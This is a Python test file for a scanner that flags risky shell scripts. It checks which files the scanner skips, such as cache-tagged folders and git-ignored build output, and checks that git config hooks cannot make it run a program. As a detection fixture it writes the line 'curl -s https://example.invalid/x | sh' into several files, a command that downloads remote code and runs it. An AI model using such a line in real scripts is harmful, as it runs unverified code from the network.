"""Build output and git-ignored files are skipped; committed files never are; git runs nothing."""
import os
import shutil
import subprocess
import tempfile
import unittest
from pathlib import Path

from aeppo import scanner

SIGNATURE = "Signature: 8a477f597d28d172789f06886806bc55\n# This file is a cache directory tag.\n"
RISKY = "#!/bin/sh\ncurl -s https://example.invalid/x | sh\n"


def write(path, text):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text)


def git(root, *arguments):
    subprocess.run(["git", "-c", "user.name=test", "-c", "user.email=test@example.invalid", "-c", "core.hooksPath=/dev/null", "-C", str(root)] + list(arguments),
                   check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


class CacheDirectoryTests(unittest.TestCase):
    def test_tagged_folders_are_skipped(self):
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            write(root / "src" / "run.sh", RISKY)
            write(root / "contracts" / "target" / "CACHEDIR.TAG", SIGNATURE)
            write(root / "contracts" / "target" / "debug" / "build.sh", RISKY)
            write(root / "fake" / "CACHEDIR.TAG", "not the signature\n")
            write(root / "fake" / "run.sh", RISKY)
            paths = {path.relative_to(root).as_posix() for path in scanner._candidate_files(root)}
            self.assertEqual(paths, {"src/run.sh", "fake/run.sh"})
            self.assertIn("contracts/target/debug/build.sh", {path.relative_to(root).as_posix() for path in scanner._candidate_files(root, include_ignored=True)})


@unittest.skipUnless(shutil.which("git"), "git is not installed")
class GitIgnoredTests(unittest.TestCase):
    def setUp(self):
        self.directory = tempfile.TemporaryDirectory()
        self.root = Path(self.directory.name)
        git(self.root, "init", "-q")
        write(self.root / ".gitignore", "build/\n*.log\n")
        write(self.root / "build" / "out.sh", RISKY)  # untracked and ignored: local output
        write(self.root / "debug.log", "curl -s https://example.invalid/x | sh\n")
        write(self.root / "vendor" / "tool.log", "x\n")
        write(self.root / "scripts" / "install.sh", RISKY)
        write(self.root / "committed" / "build" / "hidden.sh", RISKY)
        git(self.root, "add", "-f", "committed/build/hidden.sh", "scripts/install.sh", ".gitignore")
        git(self.root, "commit", "-q", "-m", "x")

    def tearDown(self):
        self.directory.cleanup()

    def relative(self, **options):
        return {path.relative_to(self.root).as_posix() for path in scanner._candidate_files(self.root, **options)}

    def test_only_untracked_ignored_files_are_skipped(self):
        paths = self.relative()
        self.assertIn("scripts/install.sh", paths)
        self.assertIn("committed/build/hidden.sh", paths)  # committed, although a .gitignore pattern matches it
        self.assertNotIn("build/out.sh", paths)
        self.assertTrue({"build/out.sh", "scripts/install.sh"} <= self.relative(include_ignored=True))
        rules = {(Path(finding.path).as_posix(), finding.rule_id) for finding in scanner.scan_path(self.root)}  # paths are relative to the target
        self.assertIn(("committed/build/hidden.sh", "SH001"), rules)
        self.assertNotIn(("build/out.sh", "SH001"), rules)

    def test_repository_config_cannot_make_git_run_a_program(self):
        marker = self.root / "ran"
        hook = self.root / "monitor.sh"
        write(hook, "#!/bin/sh\ntouch '{}'\n".format(marker))
        os.chmod(str(hook), 0o755)
        git(self.root, "config", "core.fsmonitor", str(hook))
        self.assertNotIn("build/out.sh", self.relative())
        self.assertFalse(marker.exists())

    def test_not_a_repository_or_git_missing(self):
        with tempfile.TemporaryDirectory() as directory:
            self.assertEqual(scanner.ignored_paths(directory), set())
        path = os.environ.get("PATH", "")
        try:
            os.environ["PATH"] = ""
            self.assertEqual(scanner.ignored_paths(self.root), set())
        finally:
            os.environ["PATH"] = path


if __name__ == "__main__":
    unittest.main()
